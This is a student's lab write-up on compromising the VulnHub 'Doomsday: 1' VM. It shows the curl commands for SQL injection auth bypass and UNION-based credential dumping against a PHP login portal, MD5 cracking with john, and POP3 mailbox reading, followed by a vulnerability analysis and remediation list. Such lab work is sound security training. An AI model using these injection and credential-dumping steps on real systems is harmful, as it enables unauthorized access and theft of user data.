# Vulnerability Analysis (VulnHub: Doomsday: 1)

**Name:** AINSYA BATRISYA BINTI ABDULLAH
**Student ID:** 52215125921

> Lab environment: Kali Linux attacker (`192.168.56.103`) vs. a deliberately vulnerable VM, **Doomsday: 1** from VulnHub (`192.168.56.105`), both on an isolated VirtualBox host-only network.

---

## Lab A: Reconnaissance

### 1.0 Host Discovery

![ARP scan and ping](images/labA-1-host-discovery.jpeg)

**What is the output?**

An ARP sweep of the host-only network turned up several live hosts, including `192.168.56.105`. A follow-up `ping -c 3` confirmed the host is up with a low, same-subnet latency (2–4 ms), as expected for a local VM.

```
12 Captured ARP Req/Rep packets, from 8 hosts.
192.168.56.105   08:00:27:7c:fe:c1   PCS Systemtechnik GmbH
...
PING 192.168.56.105: 3 packets transmitted, 3 received, 0% packet loss
```

### 1.1 Port Scanning

![Full port scan and detailed -sC -sV -A scan](images/labA-2-port-scanning.jpeg)

```bash
sudo nmap -p- -T4 192.168.56.105 -oN nmap-allports.txt
sudo nmap -p22,80,110,30109 -sC -sV -A 192.168.56.105 -oN nmap-detailed.txt
```

**What is the output?**

| Port | State | Service | Version |
|------|-------|---------|---------|
| 22/tcp | open | ssh | OpenSSH 7.9p1 Debian 10+deb10u1 |
| 80/tcp | open | http | Apache httpd 2.4.38 (Debian) — title: "The Stheno Corporation" |
| 110/tcp | open | pop3 | (mail service, exploited later) |
| 30109/tcp | open | unknown | not fingerprinted |

A full `-p-` sweep first, then a targeted `-sC -sV -A` scan against just the open ports, keeps the detailed scan fast while still getting banners, scripts and OS guesses.

---

## Lab B: Web Application Enumeration

### 2.0 phpMyAdmin & Login Portal

![phpMyAdmin version banner and first login SQLi probe](images/labB-1-phpmyadmin-and-login-form.jpeg)

```bash
curl -s http://192.168.56.105/phpmyadmin/ -o pma.html
cat pma.html | grep -i -E "version|phpMyAdmin [0-9]"
# PMA_VERSION:"4.6.6deb4"

curl -s -X POST http://192.168.56.105/login/index.php \
  -d "username=admin' OR '1'='1&password=x&LoginUser=Submit"
```

A phpMyAdmin install (v4.6.6deb4) was exposed, and a custom "Stheno Corporation Login Portal" was found at `/login/index.php`. A classic `' OR '1'='1` auth-bypass payload against the login form itself did not pan out directly.

### 2.1 Locating the Real Injection Point

![qUser probed without a session cookie](images/labB-2-quser-no-session.jpeg)

The portal also exposes a "search" feature taking a `qUser` parameter. Hitting it cold (no session) just bounces back to the login page:

```bash
curl -s -X POST http://192.168.56.105/login/index.php \
  -d "qUser=admin&search=Query Email"
```

**Why does this fail?** The search endpoint checks for an authenticated session before running the query, so a valid cookie has to be established first.

![Mint a session cookie via the login SQLi, then reuse it on qUser](images/labB-3-session-cookie-and-quser.jpeg)

```bash
curl -s -c cookies.txt -X POST http://192.168.56.105/login/index.php \
  -d "username=admin' OR '1'='1&password=x&LoginUser=Submit" -o login_response.html

curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
  -d "qUser=admin&search=Query Email"
```

### 2.2 Confirming the Bypass

![qUser SQLi with a valid session cookie](images/labB-4-quser-sqli-bypass.jpeg)

```bash
curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
  -d "qUser=admin' OR '1'='1&search=Query Email"
```

**Output:**
```
Account Type: Administrator
Displaying User Information of: admin' OR '1'='1 → admin@stheno.org
```

**Finding:** `qUser` is unsanitized and injectable once a session cookie is attached — the login form's `' OR '1'='1` trick is reused purely to mint that cookie.

---

## Lab C: SQL Injection Exploitation

### 3.0 Column Count & UNION Confirmation

![ORDER BY loop and UNION SELECT confirmation](images/labC-1-orderby-union-test.jpeg)

```bash
for i in 1 2 3 4 5; do
  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    -d "qUser=admin' ORDER BY $i-- -&search=Query Email" | grep -i -E "error|Displaying"
done
```

| ORDER BY | Result |
|----------|--------|
| 1 | Success — "Displaying User Information of: admin" |
| 2–5 | `Error: There is no user with the username: admin` |

→ The query backing `qUser` returns a single column, confirmed with:

```bash
curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
  -d "qUser=admin' UNION SELECT 'test123'-- -&search=Query Email"
```

### 3.1 Database Fingerprint

![UNION SELECT database()/version()](images/labC-2-union-db-version.jpeg)

```bash
curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
  -d "qUser=admin' UNION SELECT CONCAT(database(),0x3a,version())-- -&search=Query Email"
```

### 3.2 Table Enumeration

![GROUP_CONCAT over information_schema.tables](images/labC-3-union-table-names.jpeg)

```bash
curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
  -d "qUser=admin' UNION SELECT GROUP_CONCAT(table_name SEPARATOR 0x2c) FROM information_schema.tables WHERE table_schema=database()-- -&search=Query Email"
```

### 3.3 Column Enumeration (`users` table)

![Columns of the users table, table name passed as hex](images/labC-4-union-column-names.jpeg)

```bash
curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
  -d "qUser=admin' UNION SELECT GROUP_CONCAT(column_name SEPARATOR 0x2c) FROM information_schema.columns WHERE table_name=0x7573657273-- -&search=Query Email"
```

(`0x7573657273` is the hex encoding of `users`, used to avoid quoting issues in the payload.)

### 3.4 Credential Dump

![UNION dump of username:password:accountType](images/labC-5-union-dump-credentials.jpeg)

```bash
curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
  -d "qUser=admin' UNION SELECT GROUP_CONCAT(username,0x3a,password,0x3a,accountType SEPARATOR 0x0a) FROM users-- -&search=Query Email"
```

Output saved to `hashes.txt` as `username:hash:accountType` rows, one per line, for offline cracking.

---

## Lab D: Credential Cracking & Post-Exploitation

### 4.0 Offline Cracking

![hashcat attempt 1 — pure kernel, out of memory](images/labD-1-hashcat-attempt-1.jpeg)
![hashcat attempt 2 — optimized kernel (-O), still out of memory](images/labD-2-hashcat-attempt-2.jpeg)

```bash
sudo gzip -d /usr/share/wordlists/rockyou.txt.gz
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt --username
hashcat -m 0 -a 0 -O hashes.txt /usr/share/wordlists/rockyou.txt --username
```

Both hashcat runs failed with "Not enough allocatable device memory" on this VM's CPU-only OpenCL backend, so `john` was used instead:

![john cracks a Raw-MD5 hash; first SSH attempt denied](images/labD-3-john-crack-ssh-denied.jpeg)

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show --format=Raw-MD5 hashes.txt
# robert:dexter   (1 password hash cracked, 7 left)

ssh robert@192.168.56.105
# Permission denied, please try again.
```

### 4.1 Foothold via POP3

![POP3 session via nc — messages 1 and 2](images/labD-4-pop3-retr-1-2.jpeg)

```bash
nc 192.168.56.105 110
USER robert
PASS dexter
LIST
# +OK Messaging Service Open, 8 messages
```

SSH rejected `robert:dexter`, but POP3 (port 110) accepted it. Read each message with `RETR <n>`.

![Messages 3–5 — hints about a "Main Controller" source code leak](images/labD-5-pop3-retr-3-4-5.jpeg)
![Messages 6–8 — door code disclosed](images/labD-6-pop3-retr-6-7-8.jpeg)

**Loot:**

| # | From | Content |
|---|------|---------|
| 1–2 | admin@evilcorp.org / ella@evilcorp.org | Generic notices about mail server issues |
| 3 | ella@evilcorp.org | "Hello? I haven't seen you anywhere please reply." |
| 4 | NULL | "You are to report to level 34 effective immediately." |
| 5 | ella@evilcorp.org | "They are making us destroy all copies of the source code... I have sent my copy of the Main Controller to you" — **has an attachment** |
| 6 | jason@evilcorp.org | **Door code: 7589** |
| 7 | ella@evilcorp.org | "Do you really think they would do that!? Meet me at our usual spot." |
| 8 | admin@evilcorp.org | (cut off in capture — revisit) |

### 4.2 Pulling the Attachment from Message 5

![More SSH/login attempts, incl. a special-char password via curl](images/labD-7-ssh-fail-special-char-password.jpeg)

`nc` can't decode MIME attachments, and in-between, more credential combinations were tried against SSH and the login portal (needed `set +H` in zsh so `!` in the password wasn't treated as history expansion):

```bash
set +H
curl -s -c cookies_robert.txt -X POST http://192.168.56.105/login/index.php \
  -d 'username=robert&password=E3!fBv$3&LoginUser=Submit'
```

![Raw POP3 fetch of message 5 to preserve its attachment](images/labD-8-pop3-raw-fetch-attachment.jpeg)

```bash
curl -v "pop3://192.168.56.105/5" --user robert:dexter -o msg5_raw.txt
```

The raw RFC822 message was saved to `msg5_raw.txt` so the MIME attachment inside it can be extracted properly (e.g. with `munpack`/`ripmime` or Python's `email` module) rather than being mangled by a plain `nc` session.

---

## Vulnerability Analysis

### 1. What can an attacker do with each exposed service?

| Port | Service | What could an attacker do? |
|------|---------|----------------------------|
| 22/tcp | OpenSSH 7.9p1 | Brute-force or credential-stuff valid accounts found elsewhere on the box |
| 80/tcp | Apache + custom PHP app | Exploit the unsanitized `qUser` parameter for SQL injection; browse an exposed phpMyAdmin instance |
| 110/tcp | POP3 | Log in with any cracked/dumped credential and read a user's full mailbox |
| 30109/tcp | Unidentified | Unknown attack surface — worth a manual probe, especially given the "door code" found in mail |

### 2. What vulnerabilities are present?

| Finding | Vulnerability | Impact |
|---------|---------------|--------|
| `qUser` parameter on `/login/index.php` | Unsanitized input → UNION-based SQL injection | Full read access to the application's database, including credential tables |
| User passwords | Unsalted MD5 hashing | Trivially crackable with common wordlists (`rockyou.txt`) once dumped |
| POP3 | Plaintext authentication, no apparent rate limiting | Credential reuse from the web app walks straight into mailbox access |
| phpMyAdmin 4.6.6 | Outdated, end-of-life version | Known CVEs for this branch; also an unnecessary exposed admin surface |

### 3. Which is the highest risk, and why?

The `qUser` SQL injection is the highest risk: it required no prior authentication of its own (only a trivially-obtained session cookie via a textbook `' OR '1'='1'` bypass), and it directly exposed the full `users` table, including every account's password hash. Everything downstream — the cracked credential, the POP3 foothold, and the mailbox loot — traces back to this single flaw.

### 4. What attack path was built from this?

Starting from the SQL injection in `qUser`, the full `users` table was dumped, yielding an MD5 hash for `robert` that cracked instantly against `rockyou.txt` (`dexter`). SSH rejected that same credential pair, but POP3 accepted it, giving mailbox access. The mailbox then leaked an internal door code and strong hints that a leaked "Main Controller" source file (sent as an email attachment) may hold further credentials — the next logical step toward a shell and privilege escalation.

### 5. What should the remediation be?

- Parameterize the `qUser` query (or use an ORM/prepared statements) instead of concatenating user input into SQL.
- Remove or restrict the session-minting SQL injection bug in the login form itself; validate credentials with prepared statements there too.
- Hash passwords with a modern, salted algorithm (bcrypt/argon2) instead of unsalted MD5.
- Decommission or upgrade the exposed phpMyAdmin instance; it should not be reachable without its own independent authentication, if it needs to be exposed at all.
- Disable or firewall POP3 from untrusted networks, and enforce account lockout/rate limiting on both the web login and POP3.
- Investigate and close the unidentified service on port 30109.

---

## Status

- [x] Reconnaissance
- [x] Web enumeration
- [x] SQL injection (auth bypass + data extraction)
- [x] Credential cracking
- [x] POP3 foothold + mailbox loot
- [ ] Attachment from message 5 decoded (next step)
- [ ] SSH/account takeover confirmed
- [ ] Root flag

## Disclaimer

This report documents testing performed entirely within an isolated VirtualBox host-only lab against the deliberately vulnerable VulnHub image **Doomsday: 1**. No real-world systems were targeted.
